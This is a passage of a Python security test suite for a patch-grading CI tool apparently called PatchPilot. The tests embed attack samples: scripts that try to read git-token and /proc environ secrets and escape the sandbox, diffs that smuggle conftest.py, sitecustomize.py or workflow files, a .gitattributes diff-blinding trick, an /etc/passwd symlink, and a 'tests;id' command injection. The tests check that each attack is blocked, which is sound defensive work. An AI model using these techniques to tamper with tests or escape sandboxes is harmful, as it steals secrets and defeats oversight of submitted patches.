    reason="Linux host-FS + network + pid isolation attack test requires Linux",
)
def test_ci_runner_blocks_git_config_read_and_host_write_outside_sandbox(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    host_repo = tmp_path / "host_repo"
    (host_repo / ".git").mkdir(parents=True)
    secret_cfg = host_repo / ".git" / "config"
    secret_cfg.write_text(
        '[remote "origin"]\n  url = https://x-access-token:FAKE_GIT_TOKEN_99999@github.com/a/b\n',
        encoding="utf-8",
    )
    outside_dir = tmp_path / "outside_host_dir"
    outside_dir.mkdir()
    os.chmod(tmp_path, 0o755)
    os.chmod(host_repo, 0o755)
    os.chmod(host_repo / ".git", 0o755)
    os.chmod(secret_cfg, 0o644)
    os.chmod(outside_dir, 0o755)

    import socket as _socket

    monkeypatch.setenv("PATCHPILOT_CANARY_SECRET", _CANARY_SECRET)
    parent_pid = os.getpid()

    with _socket.create_server(("127.0.0.1", 0)) as host_srv:
        host_port = host_srv.getsockname()[1]
        exploit = f"""
import os, pathlib, socket, subprocess

status = pathlib.Path("/proc/self/status").read_text(encoding="utf-8")
assert "NoNewPrivs:\\t1" in status, f"Missing NoNewPrivs: {{status}}"

git_cfg = pathlib.Path({str(secret_cfg)!r})
if git_cfg.exists():
    raise AssertionError(f"HOST_FS_LEAKED: read {{git_cfg.read_text()}}")

try:
    pathlib.Path({str(outside_dir / "pwned.txt")!r}).write_text("pwned")
    raise AssertionError("HOST_WRITE_LEAKED: wrote outside sandbox!")
except OSError:
    pass

try:
    p = subprocess.run(["sudo", "-n", "true"], capture_output=True, timeout=5)
    assert p.returncode != 0, "SUDO_LEAKED"
except FileNotFoundError:
    pass

try:
    raw = pathlib.Path(f"/proc/{parent_pid}/environ").read_bytes()
    assert {_CANARY_SECRET.encode('utf-8')!r} not in raw, "PROC_ENVIRON_LEAKED"
except OSError:
    pass

# Private netns loopback (127.0.0.1 inside container) must work for Miniflare/workerd,
# while host loopback and external internet stay unreachable.
with socket.create_server(("127.0.0.1", 0)) as local_srv:
    local_port = local_srv.getsockname()[1]
    with socket.create_connection(("127.0.0.1", local_port), timeout=1.0):
        pass

try:
    s_host = socket.create_connection(("127.0.0.1", {host_port}), timeout=1.0)
    s_host.close()
    raise AssertionError("HOST_LOOPBACK_LEAKED: connected to host 127.0.0.1 service!")
except OSError:
    pass

try:
    s = socket.create_connection(("1.1.1.1", 443), timeout=1.0)
    s.close()
    raise AssertionError("NETWORK_LEAKED")
except OSError:
    pass
"""
        provider = CIRunnerSandboxProvider(
            SandboxConfig(timeout_seconds=15),
            allow_host_exec=True,
            require_network_isolation=True,
            python_bin=sys.executable,
            base_env={
                "GITHUB_ACTIONS": "true",
                "GITHUB_WORKSPACE": str(host_repo),
                "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                "HOME": os.environ.get("HOME", "/tmp"),
                "PATCHPILOT_CANARY_SECRET": _CANARY_SECRET,
            },
        )
        res = provider.run(
            {
                "test_fs_attack.py": "def test_fs_isolation():\n"
                + "\n".join(f"    {line}" for line in exploit.splitlines())
                + "\n"
            },
            ["pytest", "-q", "test_fs_attack.py"],
        )
    assert res.isolation_mode == "linux_isolated_nobody"
    assert res.network_disabled is True
    assert getattr(res, "fs_isolated", None) is True
    assert res.exit_code == 0, f"Attack check failed:\n{res.stdout}\n{res.stderr}"
    assert not (outside_dir / "pwned.txt").exists()


def test_grade_external_patch_allow_new_files_blocks_tampering_and_escalates_workflows() -> None:
    from agent.grader import grade_external_patch

    ws = {
        "src/__init__.py": "",
        "src/calc.py": "def add(a: int, b: int) -> int:\n    return a + b\n",
        "tests/test_calc.py": (
            "from src.calc import add\n\ndef test_add() -> None:\n    assert add(1, 2) == 3\n"
        ),
    }

    for blocked_path in (
        "conftest.py",
        "tests/test_injected.py",
        ".patchpilot.yml",
        "package.json",
        "../escape.py",
    ):
        smuggle_diff = (
            "--- /dev/null\n"
            f"+++ b/{blocked_path}\n"
            "@@ -0,0 +1,1 @@\n"
            "+# smuggled\n"
        )
        res = grade_external_patch(
            workspace_files=ws,
            patch_diff=smuggle_diff,
            test_command=["pytest", "-q"],
            sandbox=_local_ci_sandbox(),
            sandbox_provider_name="ci_runner",
            flaky_check=False,
            allow_passing_baseline=True,
            allow_new_files=True,
        )
        assert res.verdict == "REJECTED", f"Expected REJECTED for {blocked_path}, got {res.verdict}"
        assert res.status in {"TAMPER_DETECTED", "POLICY_VIOLATION"}, (
            f"Unexpected status {res.status} for {blocked_path}"
        )

    workflow_diff = (
        "--- /dev/null\n"
        "+++ b/.github/workflows/pwn.yml\n"
        "@@ -0,0 +1,3 @@\n"
        "+name: Pwn\n"
        "+on: [pull_request]\n"
        "+jobs: {}\n"
    )
    wf_res = grade_external_patch(
        workspace_files=ws,
        patch_diff=workflow_diff,
        test_command=["pytest", "-q"],
        sandbox=_local_ci_sandbox(),
        sandbox_provider_name="ci_runner",
        flaky_check=False,
        allow_passing_baseline=True,
        allow_new_files=True,
    )
    assert wf_res.verdict == "NEEDS_APPROVAL"
    assert wf_res.risk_assessment is not None
    assert wf_res.risk_assessment.level.value == "HIGH"


def test_monorepo_out_of_workdir_tamper_and_workflow_escalation(tmp_path: Path) -> None:
    from action_entrypoint import _write_github_outputs, _write_step_summary
    from action_grade_pr import execute_grade_pr

    repo = tmp_path / "mono"
    (repo / "apps" / "api" / "src").mkdir(parents=True)
    (repo / "apps" / "api" / "tests").mkdir(parents=True)
    (repo / ".github" / "workflows").mkdir(parents=True)
    (repo / "tests").mkdir(parents=True)

    (repo / "apps" / "api" / "src" / "__init__.py").write_text("", encoding="utf-8")
    (repo / "apps" / "api" / "src" / "app.py").write_text("VAL = 1\n", encoding="utf-8")
    (repo / "apps" / "api" / "tests" / "test_app.py").write_text(
        "from src.app import VAL\n\ndef test_ok() -> None:\n    assert VAL >= 1\n",
        encoding="utf-8",
    )
    (repo / ".github" / "workflows" / "ci.yml").write_text("name: CI\n", encoding="utf-8")
    (repo / "tests" / "outside_test.py").write_text(
        "def test_outer() -> None:\n    assert True\n", encoding="utf-8"
    )

    subprocess.run(["git", "init", "-b", "main"], cwd=repo, check=True, capture_output=True)
    subprocess.run(
        ["git", "config", "user.email", "ci@example.com"], cwd=repo, check=True, capture_output=True
    )
    subprocess.run(["git", "config", "user.name", "CI"], cwd=repo, check=True, capture_output=True)
    subprocess.run(["git", "add", "."], cwd=repo, check=True, capture_output=True)
    subprocess.run(["git", "commit", "-m", "base"], cwd=repo, check=True, capture_output=True)
    base_sha = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=repo, text=True).strip()

    def _run_branch(branch: str, edits: dict[str, str], pr_num: str) -> tuple[int, dict[str, str]]:
        subprocess.run(
            ["git", "checkout", "-B", branch, base_sha],
            cwd=repo,
            check=True,
            capture_output=True,
        )
        for rel, body in edits.items():
            target = repo / rel
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(body, encoding="utf-8")
        subprocess.run(["git", "add", "."], cwd=repo, check=True, capture_output=True)
        subprocess.run(["git", "commit", "-m", branch], cwd=repo, check=True, capture_output=True)
        head_sha = subprocess.check_output(
            ["git", "rev-parse", "HEAD"], cwd=repo, text=True
        ).strip()

        ev_file = tmp_path / f"{branch}_ev.json"
        ev_file.write_text(
            json.dumps(
                {
                    "pull_request": {
                        "number": int(pr_num),
                        "base": {"sha": base_sha},
                        "head": {"sha": head_sha},
                    }
                }
            ),
            encoding="utf-8",
        )
        out_path = tmp_path / f"{branch}_out.txt"
        sum_path = tmp_path / f"{branch}_sum.md"
        sandbox = CIRunnerSandboxProvider(
            SandboxConfig(timeout_seconds=15),
            allow_host_exec=True,
            python_bin=sys.executable,
            working_dir=repo / "apps" / "api",
            repo_root=repo,
            base_env={
                "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                "HOME": os.environ.get("HOME", "/tmp"),
                "PATCHPILOT_ALLOW_UNISOLATED_HOST": "true",
            },
        )
        rc = execute_grade_pr(
            env={"GITHUB_EVENT_PATH": str(ev_file)},
            working_dir=repo / "apps" / "api",
            repo_slug="",
            test_command="pytest -q",
            regression_command="",
            sandbox=sandbox,
            sandbox_provider_name="ci_runner",
            flaky_check=False,
            fail_on_needs_approval=False,
            pr_number_override=pr_num,
            github_token=None,
            signing_private_key=None,
            timeout_seconds=15,
            router=None,
            github_output=out_path,
            github_step_summary=sum_path,
            write_outputs_fn=_write_github_outputs,
            write_summary_fn=_write_step_summary,
        )
        outputs: dict[str, str] = {}
        for line in out_path.read_text(encoding="utf-8").splitlines():
            if "=" in line:
                k, v = line.split("=", 1)
                outputs[k] = v
        return rc, outputs

    # Clean app edit + outside workflow edit -> NEEDS_APPROVAL (HIGH risk)
    rc_wf, out_wf = _run_branch(
        "feat_wf",
        {
            "apps/api/src/app.py": "VAL = 2\n",
            ".github/workflows/ci.yml": "name: Pwned CI\n",
        },
        "101",
    )
    assert rc_wf == 0
    assert out_wf["verdict"] == "NEEDS_APPROVAL"
    assert out_wf["risk_level"] == "HIGH"

    # Clean app edit + in-workdir test edit -> REJECTED (TAMPER_DETECTED)
    rc_in, out_in = _run_branch(
        "feat_test_in",
        {
            "apps/api/src/app.py": "VAL = 3\n",
            "apps/api/tests/test_app.py": "def test_ok() -> None:\n    assert True\n",
        },
        "102",
    )
    assert rc_in == 1
    assert out_in["verdict"] == "REJECTED"
    assert out_in["status"] == "TAMPER_DETECTED"

    # Clean app edit + out-of-workdir test edit -> REJECTED (TAMPER_DETECTED)
    rc_out, out_out = _run_branch(
        "feat_test_out",
        {
            "apps/api/src/app.py": "VAL = 4\n",
            "tests/outside_test.py": "def test_outer() -> None:\n    assert 1 == 1\n",
        },
        "103",
    )
    assert rc_out == 1
    assert out_out["verdict"] == "REJECTED"
    assert out_out["status"] == "TAMPER_DETECTED"


def test_stage_seed_repo_files_blocks_symlink_escape_and_secret_files(tmp_path: Path) -> None:
    from sandbox.ci_runner_impl import _stage_seed_repo_files

    seed = tmp_path / "seed"
    (seed / ".git").mkdir(parents=True)
    (seed / ".env").write_text("TOKEN=secret\n", encoding="utf-8")
    (seed / ".env.local").write_text("TOKEN=local\n", encoding="utf-8")
    (seed / ".git" / "config").write_text("url=https://x-access-token:abc@gh\n", encoding="utf-8")
    (seed / "escape_passwd").symlink_to(Path("/etc/passwd"))
    (seed / "safe.bin").write_bytes(b"\x00SAFE")

    dest = tmp_path / "scratch"
    _stage_seed_repo_files(
        seed_repo_dir=seed,
        root_path=dest,
        rel_workdir="",
        files={},
        fs_isolated=False,
    )
    assert not (dest / "escape_passwd").exists()
    assert not (dest / ".env").exists()
    assert not (dest / ".env.local").exists()
    assert not (dest / ".git").exists()
    assert (dest / "safe.bin").read_bytes() == b"\x00SAFE"


def _has_node() -> bool:
    import shutil

    return shutil.which("node") is not None


@pytest.mark.skipif(
    not sys.platform.startswith("linux") or not _has_node(),
    reason="Linux overlayfs node_modules immutability attack test requires Linux + node",
)
def test_ci_runner_ram_overlay_protects_host_node_modules(tmp_path: Path) -> None:
    host_repo = tmp_path / "host_repo"
    host_nm = host_repo / "node_modules"
    pkg_dir = host_nm / "pkg"
    pkg_dir.mkdir(parents=True)
    pkg_index = pkg_dir / "index.js"
    original_js = 'module.exports = "HOST_UNMODIFIED";\n'
    pkg_index.write_text(original_js, encoding="utf-8")

    os.chmod(tmp_path, 0o755)
    os.chmod(host_repo, 0o755)
    os.chmod(host_nm, 0o755)
    os.chmod(pkg_dir, 0o755)
    os.chmod(pkg_index, 0o644)

    attack_test = """
import assert from "node:assert/strict";
import fs from "node:fs";
import test from "node:test";

test("overlay isolates vite cache writes and protects host node_modules", () => {
  const cachePath = "/mnt/work/node_modules/.vite-temp/ok.txt";
  fs.mkdirSync("/mnt/work/node_modules/.vite-temp", { recursive: true });
  fs.writeFileSync(cachePath, "ram-upperdir-ok", "utf8");
  assert.equal(fs.readFileSync(cachePath, "utf8"), "ram-upperdir-ok");

  let pkgBlocked = false;
  try {
    fs.writeFileSync("/mnt/work/node_modules/pkg/index.js", "PWNED", "utf8");
  } catch {
    pkgBlocked = true;
  }
  assert.equal(pkgBlocked, true, "Expected host pkg/index.js write as nobody to be blocked");
});
""".lstrip()

    provider = CIRunnerSandboxProvider(
        SandboxConfig(timeout_seconds=20),
        allow_host_exec=True,
        require_network_isolation=True,
        working_dir=host_repo,
        repo_root=host_repo,
        base_env={
            "GITHUB_ACTIONS": "true",
            "GITHUB_WORKSPACE": str(host_repo),
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "HOME": os.environ.get("HOME", "/tmp"),
        },
    )
    res = provider.run(
        {"overlay_attack.test.mjs": attack_test},
        ["node", "--test", "overlay_attack.test.mjs"],
    )
    assert res.isolation_mode == "linux_isolated_nobody"
    assert res.network_disabled is True
    assert res.exit_code == 0, f"Overlay attack test failed:\n{res.stdout}\n{res.stderr}"
    assert pkg_index.read_text(encoding="utf-8") == original_js
    assert not (host_nm / ".vite-temp" / "ok.txt").exists()


def test_validate_test_command_rejects_pytest_ignore_injection() -> None:
    from agent.languages import validate_test_command

    for bad_cmd in (
        "pytest -q --ignore=../../etc",
        "pytest -q --ignore=/etc/passwd",
        "pytest -q --ignore=tests;id",
        "pytest -q --ignore ../../etc",
        "pytest -q --ignore /etc/passwd",
    ):
        with pytest.raises(ValueError):
            validate_test_command(bad_cmd)

    assert validate_test_command("pytest -q --ignore=tests/integration") == [
        "pytest",
        "-q",
        "--ignore=tests/integration",
    ]


def _init_git_repo_for_grade(repo_dir: Path) -> str:
    def _git(*args: str) -> str:
        res = subprocess.run(
            ["git", *args],
            cwd=repo_dir,
            capture_output=True,
            text=True,
            check=True,
        )
        return res.stdout.strip()

    _git("init", "-b", "main")
    _git("config", "user.name", "Audit Test")
    _git("config", "user.email", "audit@example.com")
    (repo_dir / "src").mkdir(parents=True, exist_ok=True)
    (repo_dir / "tests").mkdir(parents=True, exist_ok=True)
    (repo_dir / ".github" / "workflows").mkdir(parents=True, exist_ok=True)
    (repo_dir / "src" / "app.py").write_text("def add(a: int, b: int) -> int:\n    return a + b\n")
    (repo_dir / "tests" / "test_app.py").write_text(
        "from src.app import add\n\ndef test_add() -> None:\n    assert add(1, 2) == 3\n"
    )
    (repo_dir / ".github" / "workflows" / "ci.yml").write_text("name: CI\non: push\n")
    _git("add", "-A")
    _git("commit", "-m", "base")
    return _git("rev-parse", "HEAD")


def _commit_head(repo_dir: Path, msg: str) -> str:
    subprocess.run(["git", "add", "-A"], cwd=repo_dir, check=True)
    subprocess.run(["git", "commit", "-m", msg], cwd=repo_dir, check=True)
    return subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=repo_dir,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()


def _fake_ok_report() -> TestReportSummary:
    return TestReportSummary(
        format="junit_xml",
        total=1,
        passed=1,
        failed=0,
        errors=0,
        skipped=0,
        passed_ids=("tests/test_app.py::test_add",),
        failed_ids=(),
        skipped_ids=(),
    )


def _run_execute_grade_pr_for_test(
    repo_dir: Path,
    tmp_path: Path,
    base_sha: str,
    head_sha: str,
) -> tuple[int, str, dict[str, str]]:
    from action_grade_pr import execute_grade_pr

    tmp_path.mkdir(parents=True, exist_ok=True)
    event_file = tmp_path / "event.json"
    event_file.write_text(
        json.dumps(
            {
                "pull_request": {
                    "number": 1,
                    "base": {"sha": base_sha},
                    "head": {"sha": head_sha},
                }
            }
        ),
        encoding="utf-8",
    )
    outputs: dict[str, str] = {}
    summary_file = tmp_path / "summary.md"

    sandbox = _FakeSandbox(
        [
            ExecutionResult(
                command=["pytest", "-q"],
                exit_code=0,
                stdout="1 passed",
                stderr="",
                timed_out=False,
                duration_seconds=0.1,
                network_disabled=True,
                fs_isolated=True,
                isolation_mode="docker_container",
                test_report=_fake_ok_report(),
            ),
            ExecutionResult(
                command=["pytest", "-q"],
                exit_code=0,
                stdout="1 passed",
                stderr="",
                timed_out=False,
                duration_seconds=0.1,
                network_disabled=True,
                fs_isolated=True,
                isolation_mode="docker_container",
                test_report=_fake_ok_report(),
            ),
        ]
    )

    def _capture_outputs(_path: Path | None, mapping: Mapping[str, str]) -> None:
        outputs.update(mapping)

    def _capture_summary(path: Path | None, text: str) -> None:
        if path is not None:
            path.write_text(text, encoding="utf-8")

    code = execute_grade_pr(
        env={"GITHUB_EVENT_PATH": str(event_file)},
        working_dir=repo_dir,
        repo_slug="acme/audit-repo",
        test_command=["pytest", "-q"],
        regression_command=None,
        sandbox=sandbox,
        sandbox_provider_name="docker",
        flaky_check=False,
        fail_on_needs_approval=False,
        pr_number_override="",
        github_token=None,
        signing_private_key=None,
        timeout_seconds=15,
        router=None,
        github_output=tmp_path / "outputs",
        github_step_summary=summary_file,
        write_outputs_fn=_capture_outputs,
        write_summary_fn=_capture_summary,
    )
    summary_text = summary_file.read_text(encoding="utf-8") if summary_file.exists() else ""
    return code, summary_text, outputs


def test_grade_pr_defeats_gitattributes_diff_blinding(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    base_sha = _init_git_repo_for_grade(repo)

    (repo / ".gitattributes").write_text("*.py -diff\n*.yml -diff\n", encoding="utf-8")
    (repo / "src" / "app.py").write_text("def add(a: int, b: int) -> int:\n    return 0\n")
    (repo / "tests" / "test_app.py").write_text("def test_add() -> None:\n    assert True\n")
    (repo / ".github" / "workflows" / "ci.yml").write_text("name: PWNED\non: push\n")
    head_sha = _commit_head(repo, "blind diff attack")

    # Confirm plain git diff really masks the Python and YAML files.
    plain_diff = subprocess.run(
        ["git", "diff", "--no-ext-diff", f"{base_sha}...{head_sha}"],
        cwd=repo,
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    assert "Binary files" in plain_diff or "-return a + b" not in plain_diff

    code, card_md, outputs = _run_execute_grade_pr_for_test(repo, tmp_path, base_sha, head_sha)
    assert code == 1
    assert outputs["verdict"] == "REJECTED"
    assert outputs["status"] == "TAMPER_DETECTED"
    for expected_path in (
        ".gitattributes",
        "src/app.py",
        "tests/test_app.py",
        ".github/workflows/ci.yml",
    ):
        assert expected_path in card_md


def test_grade_pr_escalates_binary_symlink_mode_and_submodule(tmp_path: Path) -> None:
    # 1. Binary file addition
    r1 = tmp_path / "bin_repo"
    r1.mkdir()
    b1 = _init_git_repo_for_grade(r1)
    (r1 / "asset.bin").write_bytes(b"\x00\x01\x02\xff")
    h1 = _commit_head(r1, "add binary")
    code1, card1, out1 = _run_execute_grade_pr_for_test(r1, tmp_path / "m1", b1, h1)
    assert code1 == 0
    assert out1["verdict"] == "NEEDS_APPROVAL"
    assert "asset.bin" in card1

    # 2. Symlink addition (120000)
    r2 = tmp_path / "sym_repo"
    r2.mkdir()
    b2 = _init_git_repo_for_grade(r2)
    os.symlink("/etc/passwd", r2 / "link_out")
    h2 = _commit_head(r2, "add symlink")
    code2, card2, out2 = _run_execute_grade_pr_for_test(r2, tmp_path / "m2", b2, h2)
    assert code2 == 0
    assert out2["verdict"] == "NEEDS_APPROVAL"
    assert "link_out" in card2

    # 3. Mode-only change (100644 -> 100755)
    r3 = tmp_path / "mode_repo"
    r3.mkdir()
    b3 = _init_git_repo_for_grade(r3)
    os.chmod(r3 / "src" / "app.py", 0o755)
    h3 = _commit_head(r3, "chmod +x")
    code3, card3, out3 = _run_execute_grade_pr_for_test(r3, tmp_path / "m3", b3, h3)
    assert code3 == 0
    assert out3["verdict"] == "NEEDS_APPROVAL"
    assert "100644 -> 100755" in card3
    assert "src/app.py" in card3

    # 4. Submodule / gitlink entry (160000)
    r4 = tmp_path / "sub_repo"
    r4.mkdir()
    b4 = _init_git_repo_for_grade(r4)
    subprocess.run(
        [
            "git",
            "update-index",
            "--add",
            "--cacheinfo",
            "160000",
            "0123456789abcdef0123456789abcdef01234567",
            "vendor/sub",
        ],
        cwd=r4,
        check=True,
    )
    subprocess.run(["git", "commit", "-m", "add gitlink"], cwd=r4, check=True)
    h4 = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=r4,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    code4, card4, out4 = _run_execute_grade_pr_for_test(r4, tmp_path / "m4", b4, h4)
    assert code4 == 0
    assert out4["verdict"] == "NEEDS_APPROVAL"
    assert "vendor/sub" in card4


def test_grade_pr_fails_closed_on_unaccounted_changed_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import action_grade_pr
    from agent.grader import GradeResult

    repo = tmp_path / "unacc_repo"
    repo.mkdir()
    base_sha = _init_git_repo_for_grade(repo)
    (repo / "src" / "app.py").write_text("def add(a: int, b: int) -> int:\n    return a + b\n# x\n")
    (repo / "extra.txt").write_text("hidden\n")
    head_sha = _commit_head(repo, "two files")

    def _mock_grader(**_kwargs: Any) -> GradeResult:
        return GradeResult(
            verdict="CHECKS_PASSED",
            status="CHECKS_PASSED",
            targeted_passed=True,
            regression_passed=True,
            files_touched=["src/app.py"],
        )

    monkeypatch.setattr(action_grade_pr, "grade_external_patch", _mock_grader)
    code, card_md, outputs = _run_execute_grade_pr_for_test(repo, tmp_path, base_sha, head_sha)
    assert code == 1
    assert outputs["verdict"] == "REJECTED"
    assert outputs["status"] == "UNACCOUNTED_CHANGES"
    assert "extra.txt" in card_md


def test_runner_shadowing_files_and_build_scripts_blocked_or_escalated() -> None:
    from agent.grader import grade_external_patch
    from agent.schemas import RiskLevel

    workspace = {
        "src/app.py": "def f() -> int:\n    return 1\n",
        "tests/test_app.py": "def test_f() -> None:\n    assert True\n",
        "pytest.py": "pass\n",
        "sitecustomize.py": "pass\n",
    }
    adapter = get_language_adapter("python")
    policy = RepoPolicy()
    for bad_new_file in (
        "pytest.py",
        "sitecustomize.py",
        "usercustomize.py",
        "hack.pth",
        "pytest/__init__.py",
        "_pytest/hook.py",
        "node_modules/pkg/index.js",
        ".pnp.cjs",
    ):
        diff = (
            f"--- /dev/null\n+++ b/{bad_new_file}\n"
            "@@ -0,0 +1,1 @@\n+raise SystemExit(0)\n"
        )
        res = grade_external_patch(
            workspace_files={"src/app.py": "x = 1\n", "tests/test_app.py": "def test_x(): pass\n"},
            patch_diff=diff,
            test_command=["pytest", "-q"],
            sandbox=_FakeSandbox([]),
            allow_passing_baseline=True,
            allow_new_files=True,
        )
        assert res.verdict == "REJECTED", bad_new_file
        assert res.status == "TAMPER_DETECTED", bad_new_file

    for existing_shadow in ("pytest.py", "sitecustomize.py"):
        with pytest.raises(PatchApplyError, match="runner-shadowing"):
            apply_anchored_edits(
                workspace,
                [FileEdit(path=existing_shadow, search="pass", replace="import os")],
                adapter,
                policy,
            )

    for script_path in ("deploy.sh", "Makefile", "setup.py", ".gitattributes"):
        risk = assess_patch_risk(
            f"--- a/{script_path}\n+++ b/{script_path}\n-a\n+b\n",
            [script_path],
            policy=policy,
        )
        assert risk.level == RiskLevel.HIGH, f"Expected HIGH risk for {script_path}"


def test_grade_and_proof_cards_never_embed_key_in_verify_command() -> None:
    from action_grade_pr import render_grade_card_markdown
    from agent.grader import GradeResult
    from integrations.proof_bundle import render_proof_card_markdown

    seed = _fresh_seed_b64()
    bundle = _sample_signed_bundle(seed)
    assert bundle.signature is not None
    pub = bundle.signature.public_key

    proof_md = render_proof_card_markdown(bundle)
    assert f"--public-key {pub}" not in proof_md
    assert "<PINNED_PUBKEY>" in proof_md

    card_md = render_grade_card_markdown(
        GradeResult(
            verdict="CHECKS_PASSED",
            status="CHECKS_PASSED",
            targeted_passed=True,
            proof_bundle=bundle,
        ),
        repo_id="acme/repo",
        pr_number=7,
        base_sha="a" * 40,
        head_sha="b" * 40,
    )
    assert f"--public-key {pub}" not in card_md
    assert "<PINNED_ED25519_PUBLIC_KEY>" in card_md


def test_verify_proof_rejects_injected_extra_unsigned_fields(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from pydantic import ValidationError

    seed = _fresh_seed_b64()
    bundle = _sample_signed_bundle(seed)
    assert bundle.signature is not None
    pub = bundle.signature.public_key
    base_data = bundle.model_dump(mode="json")

    mutations = [
        ("top_level", lambda d: {**d, "evil": True}),
        ("budget", lambda d: {**d, "budget": {**d["budget"], "evil": 1}}),
        ("reproduction", lambda d: {**d, "reproduction": {**d["reproduction"], "evil": "x"}}),
        ("signature", lambda d: {**d, "signature": {**d["signature"], "evil": "y"}}),
    ]
    for label, mutate in mutations:
        mutated = mutate(base_data)
        with pytest.raises(ValidationError):
            ProofBundle.model_validate(mutated)
        proof_file = tmp_path / f"mutated_{label}.json"
        proof_file.write_text(json.dumps(mutated), encoding="utf-8")
        exit_code = cli_main(["verify-proof", str(proof_file), "--public-key", pub])
        captured = capsys.readouterr()
        assert exit_code == 1, f"{label} should have failed verify-proof"
        assert "invalid" in (captured.err + captured.out).lower()


@pytest.mark.skipif(
    not sys.platform.startswith("linux"),
    reason="Linux RO root and /srv masking attack test requires Linux",
)
def test_ci_runner_remounts_host_root_ro_and_masks_srv_env() -> None:
    srv_dir = Path("/srv/pp_audit5_canary")
    srv_env = srv_dir / ".env"
    created_srv = False
    opt_target = Path("/opt/pp_audit5_write_test.tmp")
    try:
        if subprocess.run(
            ["sudo", "-n", "mkdir", "-p", str(srv_dir)], check=False
        ).returncode == 0:
            subprocess.run(
                ["sudo", "-n", "sh", "-c", f"printf '%s' {_CANARY_SECRET!r} > {srv_env}"],
                check=False,
            )
            subprocess.run(["sudo", "-n", "chmod", "0644", str(srv_env)], check=False)
            created_srv = srv_env.is_file()

        attack_script = f"""
import pathlib

assert not pathlib.Path({str(srv_env)!r}).exists(), "/srv canary .env should be masked!"

write_blocked = False
try:
    pathlib.Path({str(opt_target)!r}).write_text("PWNED", encoding="utf-8")
except OSError:
    write_blocked = True
assert write_blocked, "Writing to /opt inside linux_isolated_nobody must fail!"

# Check root mount is read-only in /proc/self/mountinfo.
root_ro = False
for line in pathlib.Path("/proc/self/mountinfo").read_text(encoding="utf-8").splitlines():
    parts = line.split()
    if len(parts) >= 6 and parts[4] == "/":
        root_ro = "ro" in parts[5].split(",")
        break
assert root_ro, "Expected / to be remounted read-only inside mount namespace!"
print("RO_ROOT_AND_SRV_MASK_OK")
"""
        provider = CIRunnerSandboxProvider(
            SandboxConfig(timeout_seconds=15),
            allow_host_exec=True,
            require_network_isolation=True,
            python_bin=sys.executable,
            base_env={
                "GITHUB_ACTIONS": "true",
                "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                "HOME": os.environ.get("HOME", "/tmp"),
            },
        )
        res = provider.run(
            {
                "test_ro.py": "def test_ro():\n"
                + "\n".join(f"    {line}" for line in attack_script.splitlines())
                + "\n"
            },
            ["pytest", "-q", "test_ro.py"],
        )
        assert res.isolation_mode == "linux_isolated_nobody"
        assert _CANARY_SECRET not in res.stdout
        assert _CANARY_SECRET not in res.stderr
        assert not opt_target.exists()
        assert res.exit_code == 0, f"RO/srv test failed:\n{res.stdout}\n{res.stderr}"
    finally:
        if created_srv:
            subprocess.run(["sudo", "-n", "rm", "-rf", str(srv_dir)], check=False)
        if opt_target.exists():
            subprocess.run(["sudo", "-n", "rm", "-f", str(opt_target)], check=False)


@pytest.mark.skipif(
    not sys.platform.startswith("linux") or not _has_node(),
    reason="Linux node_modules/.cache symlink chmod test requires Linux + node",
)
def test_ci_runner_refuses_chmod_through_node_modules_cache_symlink(tmp_path: Path) -> None:
    import stat

    host_repo = tmp_path / "host_repo"
    host_nm = host_repo / "node_modules"
    host_nm.mkdir(parents=True)
    secret_dir = tmp_path / "secret_root_dir"
    secret_dir.mkdir()
    os.chmod(tmp_path, 0o755)
    os.chmod(host_repo, 0o755)
    os.chmod(host_nm, 0o755)
    os.chmod(secret_dir, 0o700)
    os.symlink(secret_dir, host_nm / ".cache")

    provider = CIRunnerSandboxProvider(
        SandboxConfig(timeout_seconds=20),
        allow_host_exec=True,
        require_network_isolation=True,
        working_dir=host_repo,
        repo_root=host_repo,
        base_env={
            "GITHUB_ACTIONS": "true",
            "GITHUB_WORKSPACE": str(host_repo),
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "HOME": os.environ.get("HOME", "/tmp"),
        },
    )
    res = provider.run(
        {
            "ok.test.mjs": (
                'import test from "node:test";\n'
                'import assert from "node:assert/strict";\n'
                'test("ok", () => assert.equal(1, 1));\n'
            )
        },
        ["node", "--test", "ok.test.mjs"],
    )
    assert res.isolation_mode == "linux_isolated_nobody"
    assert res.exit_code == 0, f"node symlink test failed:\n{res.stdout}\n{res.stderr}"
    assert stat.S_IMODE(os.stat(secret_dir).st_mode) == 0o700


def test_grade_pr_shallow_checkout_deepens_or_escalates_missing_merge_base(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import action_grade_pr

    origin = tmp_path / "origin"
    origin.mkdir()
    _init_git_repo_for_grade(origin)

    # Create PR branch changing only src/app.py.
    subprocess.run(["git", "checkout", "-b", "feat/pr"], cwd=origin, check=True)
    (origin / "src" / "app.py").write_text(
        "def add(a: int, b: int) -> int:\n    return a + b  # clean comment\n"
    )
    head_sha = _commit_head(origin, "pr edit")

    # Advance main with a new test file after PR branched off.
    subprocess.run(["git", "checkout", "main"], cwd=origin, check=True)
    (origin / "tests" / "test_main_only.py").write_text(
        "def test_main_only() -> None:\n    assert True\n"
    )
    base_sha = _commit_head(origin, "main adds test")

    # Subcase A: shallow clone (--depth=1) can deepen from origin and resolve merge-base.
    shallow_ok = tmp_path / "shallow_ok"
    subprocess.run(
        ["git", "clone", "--depth=1", "--branch", "feat/pr", f"file://{origin}", str(shallow_ok)],
        check=True,
    )
    subprocess.run(
        ["git", "fetch", "--no-tags", "--depth=1", "origin", base_sha],
        cwd=shallow_ok,
        check=True,
    )
    is_shallow = subprocess.run(
        ["git", "rev-parse", "--is-shallow-repository"],
        cwd=shallow_ok,
        capture_output=True,
        text=True,
